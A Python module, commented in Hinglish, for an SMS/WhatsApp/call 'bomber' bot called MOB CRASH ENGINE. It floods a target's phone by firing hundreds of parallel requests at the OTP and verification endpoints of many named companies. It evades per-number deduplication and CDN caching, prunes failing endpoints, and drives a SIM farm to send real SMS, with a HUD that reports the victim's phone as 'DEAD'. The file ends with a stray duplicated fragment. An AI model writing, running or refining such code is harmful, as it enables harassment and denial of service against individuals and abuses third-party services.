# -*- coding: utf-8 -*-
"""
MOB CRASH ENGINE v2  —  "REACTOR"
======================================
Target ke phone ko SMS/WhatsApp/Call ki baadh se freeze karta hai.

Kaise kaam karta hai:
  • Har live API ek "lane". Number ke 3 format variants (10-digit,
    91-prefix, 0-prefix) se lanes 3x -> API ka per-number dedupe tootta hai.
  • 96 / 192 / 320 parallel workers (asyncio) — koi sleep nahi.
  • Dead lane auto-prune: 5 consecutive fail = lane out, speed never drops.
  • Live REACTOR HUD: pulse sparkline, core heat bar, kill-feed, phone status.
  • Poora engine asyncio task me -> bot block nahi hota, background me storm.
"""

import asyncio
import random
import time

import aiohttp

from bombers import API_CONFIGS, prepare, BOMBER_STOP

try:
    import certifi
    import ssl as _ssl
    _SSL = _ssl.create_default_context(cafile=certifi.where())
except Exception:
    _SSL = True

MODES = {
    "hard":   {"label": "⚡ HARD",   "workers": 96,  "hits": 3, "farm_hits": 1,
               "variants": ("plain",),           "status": "🥵 MELTING"},
    "insane": {"label": "🔥 INSANE", "workers": 192, "hits": 5, "farm_hits": 1,
               "variants": ("plain", "cc"),      "status": "🔥 BURNING"},
    "nuke":   {"label": "☠️ NUKE",   "workers": 360, "hits": 8, "farm_hits": 2,
               "variants": ("plain", "cc", "zero"), "status": "☠️ DEAD"},
}
DEFAULT_MODE = "insane"

_TYPE_RANK = {"whatsapp": 3, "sms": 2, "call": 1}

# Probe-confirmed fast lanes -> extra weight (pehli wave hi dhamaka)
_CONFIRMED = {
    "Country Delight", "Country Delight 2", "Dalfak", "DeHaat", "PakhshShop",
    "Paklean", "Revv", "Shikho SMS", "Shikho Activity", "Swipe", "KPN WhatsApp",
    "Swiggy Voice Call", "Swiggy Call Verification", "AliBaba", "Chechilas",
    "HovalVakil", "HovalVakil SMS", "Mobit", "Ghabzino", "Tagmond", "ElectraStore",
    "Flightio", "MoboGift", "TitoMarket", "WorkIndia",
}
_CONFIRMED_LOWER = {n.lower() for n in _CONFIRMED}

_SPARK = "▁▂▃▄▅▆▇█"
_HUD_TOP = "┏━━━━━━━━━━━━━━━━━━━━━━━━━┓"
_HUD_BOT = "┗━━━━━━━━━━━━━━━━━━━━━━━━━┛"


def hud(rows) -> str:
    """Monospace control-room box — emoji ke saath bhi left edge aligned."""
    body = "\n".join("┃ " + str(r) for r in rows)
    return f"<pre>{_HUD_TOP}\n{body}\n{_HUD_BOT}</pre>"


def heat_bar(frac: float, width: int = 10) -> str:
    frac = max(0.0, min(1.0, frac))
    n = int(frac * width)
    return "█" * n + "░" * (width - n)


def _spark(vals) -> str:
    if not vals:
        return _SPARK[0] * 12
    mx = max(vals) or 1
    return "".join(_SPARK[min(7, int(v / mx * 7))] for v in vals[-12:])


def _variant_phone(number: str, variant: str) -> str:
    if variant == "cc":
        return "91" + number
    if variant == "zero":
        return "0" + number
    return number


def sim_slots(sims) -> list:
    """Device ke sims field ko slot numbers me badalta hai (har format safe)."""
    if not sims:
        return []
    items = list(sims.values()) if isinstance(sims, dict) else (sims if isinstance(sims, list) else [])
    out = []
    for it in items:
        if isinstance(it, dict):
            v = it.get("slot", it.get("simSlot", it.get("sim_slot", 0)))
            try:
                out.append(int(v))
            except Exception:
                out.append(0)
        elif isinstance(it, (int, float)):
            out.append(int(it))
        elif isinstance(it, str) and it.isdigit():
            out.append(int(it))
    return out or [0]


def build_lanes(mode: str = DEFAULT_MODE):
    """(config, variant, weight) ka flat deck — round-robin fire ke liye."""
    cfg_mode = MODES.get(mode, MODES[DEFAULT_MODE])
    lanes = []
    for cfg in API_CONFIGS:
        t = cfg.get("type")
        if t not in ("sms", "whatsapp", "call"):
            continue
        base = _TYPE_RANK.get(t, 1)
        if cfg.get("name", "").lower() in _CONFIRMED_LOWER:
            base *= 2
        for variant in cfg_mode["variants"]:
            lanes.append((cfg, variant, base))
    lanes.sort(key=lambda x: -x[2])   # SMS/WA first -> instant notification storm
    return lanes, cfg_mode


def _cb_url(url: str) -> str:
    """GET cache-buster — CDN/edge cache bypass."""
    return url + ("&_cb=" if "?" in url else "?_cb=") + str(random.randint(100000, 999999))


async def _fire(sess, cfg, phone):
    try:
        url, method, headers, data = prepare(cfg, phone)
        if method == "GET":
            url = _cb_url(url)
        async with sess.request(
            method, url, headers=headers, data=data,
            timeout=aiohttp.ClientTimeout(total=8, connect=3), ssl=_SSL
        ) as r:
            await r.read()
            return 200 <= r.status < 300
    except Exception:
        return False


def _phone_state(rate: int, frac: float) -> str:
    if frac < 0.12:
        return "🟡 LOCKING"
    if rate >= 180:
        return "💀 DEAD"
    if rate >= 120:
        return "☠️ FREEZING"
    if rate >= 60:
        return "🔥 MELTING"
    if rate >= 20:
        return "🥵 HOT"
    return "🟠 WARMING"


_SKULL = ("   ▄▄▄▄▄▄▄\n"
          " ▄█▀▀▀▀▀▀▀█▄\n"
          "█▀ ▄▄   ▄▄ ▀█\n"
          "█  ██   ██  █\n"
          "█▄ ▀▀▄▄▄▀▀ ▄█\n"
          " ▀█▄▄▄▄▄▄▄█▀\n"
          "   ▀▀▀▀▀▀▀")


async def run_mobcrash(bot, chat_id, progress_id, number, duration, mode=DEFAULT_MODE,
                       device_provider=None, device_sender=None,
                       farm_message="💀 SHURU X", farm_hits=1):
    """
    Returns (api_hits, api_fails, farm_hits_done).
    device_provider  -> async fn() -> list[device dict]  (SIM farm)
    device_sender    -> async fn(fb_url, dev_id, sim, to, msg) -> bool
    BOMBER_STOP[chat_id] = True -> turant stop.
    """
    lanes, cfg_mode = build_lanes(mode)
    if not lanes:
        try:
            await bot.edit_message_text(
                "⚠️ <b>Mob Crash: koi API configured nahi hai!</b>",
                chat_id=chat_id, message_id=progress_id, parse_mode="HTML")
        except Exception:
            pass
        return 0, 0

    duration = max(10, int(duration))
    deadline = time.time() + duration
    t0 = time.time()
    BOMBER_STOP[chat_id] = False

    hits = 0
    fails = 0
    attempts = 0
    per_sec = []
    feed = []
    dead = set()
    lane_fail = {}
    cursor = 0
    lock = asyncio.Lock()
    cursor_lock = asyncio.Lock()
    peak = 0
    farm_devs = 0
    farm_ok = 0
    farm_fail = 0

    deck = []
    for idx, (cfg, variant, weight) in enumerate(lanes):
        deck.extend([idx] * (weight * cfg_mode["hits"]))
    random.shuffle(deck)
    n_deck = len(deck)
    n_lanes = len(lanes)
    workers = cfg_mode["workers"]

    async def _next_lane():
        nonlocal cursor
        async with cursor_lock:
            for _ in range(n_deck):
                idx = deck[cursor % n_deck]
                cursor += 1
                if idx not in dead:
                    return idx
            return None

    async def farm_storm():
        """SIM farm: har online device se target ko REAL SMS."""
        nonlocal farm_devs, farm_ok, farm_fail
        if device_provider is None or device_sender is None:
            return
        try:
            devices = await device_provider() or []
        except Exception:
            devices = []
        deck_f = []
        for dv in devices:
            fb_url, dev_id = dv.get("fb_url"), (dv.get("dev_id") or dv.get("id"))
            if not fb_url or not dev_id:
                continue
            for slot in sim_slots(dv.get("sims")):
                deck_f.append((fb_url, dev_id, slot))
        if not deck_f:
            return
        random.shuffle(deck_f)
        deck_f = deck_f * max(1, int(farm_hits))
        farm_devs = len(deck_f)
        pos = 0
        flock = asyncio.Lock()

        async def fw():
            nonlocal pos, farm_ok, farm_fail
            while time.time() < deadline and not BOMBER_STOP.get(chat_id):
                async with flock:
                    if pos >= len(deck_f):
                        return
                    tgt = deck_f[pos]
                    pos += 1
                try:
                    okey = await device_sender(tgt[0], tgt[1], tgt[2], number, farm_message)
                except Exception:
                    okey = False
                async with lock:
                    if okey:
                        farm_ok += 1
                    else:
                        farm_fail += 1

        pool = max(16, min(160, farm_devs // 8 or 16))
        await asyncio.gather(*[asyncio.create_task(fw()) for _ in range(pool)])

    conn = aiohttp.TCPConnector(limit=0, limit_per_host=0, ssl=_SSL,
                                enable_cleanup_closed=True)
    async with aiohttp.ClientSession(connector=conn) as sess:

        async def worker():
            nonlocal hits, fails, attempts
            while time.time() < deadline and not BOMBER_STOP.get(chat_id):
                if len(dead) >= n_lanes:
                    return
                idx = await _next_lane()
                if idx is None:
                    await asyncio.sleep(0.02)
                    continue
                cfg, variant, _w = lanes[idx]
                ok = await _fire(sess, cfg, _variant_phone(number, variant))
                async with lock:
                    attempts += 1
                    cur = per_sec[-1] if per_sec else None
                    if ok:
                        hits += 1
                        lane_fail[idx] = 0
                        feed.append(cfg.get("name", "API"))
                        del feed[:-6]
                        if cur is not None:
                            cur[0] += 1
                    else:
                        fails += 1
                        lane_fail[idx] = lane_fail.get(idx, 0) + 1
                        if lane_fail[idx] >= 5:
                            dead.add(idx)
                        if cur is not None:
                            cur[1] += 1

        async def ticker():
            nonlocal peak
            while time.time() < deadline and not BOMBER_STOP.get(chat_id):
                cur = [0, 0]
                per_sec.append(cur)
                await asyncio.sleep(1.0)
                if per_sec and per_sec[-1] is not cur:
                    per_sec.append(cur)
                peak = max(peak, cur[0])

        async def progress():
            while time.time() < deadline and not BOMBER_STOP.get(chat_id):
                await asyncio.sleep(2.0)
                now = time.time()
                el = max(0.1, now - t0)
                left = max(0, int(deadline - now))
                frac = min(1.0, el / duration)
                live = n_lanes - len(dead)
                secs = [x[0] for x in per_sec[-12:]]
                rate = int(hits / el)
                core = min(1.0, rate / 220.0)
                skull = "☠️" if int(now * 2) % 2 else "💀"
                kill = " › ".join(dict.fromkeys(x[:13] for x in feed[-3:])) or "waiting..."
                rows = [
                    f"☠ TARGET  ▸ {number}",
                    f"🧵 THREADS ▸ {workers}",
                    f"📡 LANES   ▸ {live}/{n_lanes}",
                    f"💥 IMPACT  ▸ {hits:,}",
                    f"🚀 RATE    ▸ {rate:,}/s",
                ]
                if device_provider is not None:
                    rows.append(f"📲 FARM    ▸ {farm_ok:,}" + (f"/{farm_devs:,}" if farm_devs else " loading"))
                txt = (
                    f"{skull} <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗠𝗢𝗕 𝗖𝗥𝗔𝗦𝗛</b> {skull}\n"
                    f"{cfg_mode['label']} ▸ <b>𝗥𝗘𝗔𝗖𝗧𝗢𝗥 𝗖𝗥𝗜𝗧𝗜𝗖𝗔𝗟</b>\n"
                    + hud(rows) + "\n\n"
                    f"<b>PULSE</b> <code>{_spark(secs)}</code>\n"
                    f"<b>CORE</b>  <code>{heat_bar(core)}</code> <b>{int(core*100)}%</b>\n"
                    f"<b>KILL FEED</b> ▸ {kill}\n"
                    f"📱 <b>PHONE</b> ▸ {_phone_state(rate, frac)}\n"
                    f"⏱ <b>{left}s</b> left  •  🛑 stop: <b>STOP BLAST</b>"
                )
                try:
                    await bot.edit_message_text(txt, chat_id=chat_id,
                                                message_id=progress_id, parse_mode="HTML")
                except Exception:
                    pass

        tasks = [asyncio.create_task(worker()) for _ in range(workers)]
        farm_task = asyncio.create_task(farm_storm())
        tick = asyncio.create_task(ticker())
        prog = asyncio.create_task(progress())
        try:
            await asyncio.wait(tasks, timeout=max(0.1, deadline - time.time()) + 0.5)
        finally:
            for t in tasks + [farm_task, tick, prog]:
                if not t.done():
                    t.cancel()

    el = max(0.1, time.time() - t0)
    rate = int(hits / el)
    if hits >= 800:
        status, badge = "💀 DEAD", "NUCLEAR"
    elif hits >= 250:
        status, badge = "☠️ FREEZE", "BRUTAL"
    elif hits >= 60:
        status, badge = "🔥 MELTING", "HOT"
    else:
        status, badge = "🥵 HOT", "WARM"

    try:
        await bot.edit_message_text(
            f"💀 <b>𝗧𝗔𝗥𝗚𝗘𝗧 𝗗𝗢𝗪𝗡</b> 💀\n"
            f"<pre>{_SKULL}</pre>\n"
            + hud([
                f"☠ {number}",
                f"💥 IMPACT  ▸ {hits:,}",
                f"🚀 AVG     ▸ {rate:,}/s",
                f"🔥 PEAK    ▸ {peak:,}/s",
                f"🧵 THREADS ▸ {workers}",
                f"📡 LANES   ▸ {n_lanes - len(dead)}/{n_lanes}",
            ] + ([f"📲 FARM    ▸ {farm_ok:,}/{farm_devs:,}"] if device_provider is not None else [])) + "\n"
            f"📱 <b>PHONE STATUS ▸ {status}</b>\n"
            f"🏅 <b>RATING ▸ {badge}</b>\n\n"
            f"<i>Blast complete — target ka phone notification storm se chat-pat.</i>",
            chat_id=chat_id, message_id=progress_id, parse_mode="HTML")
    except Exception:
        pass
    return hits, fails, farm_ok
, farm_ok
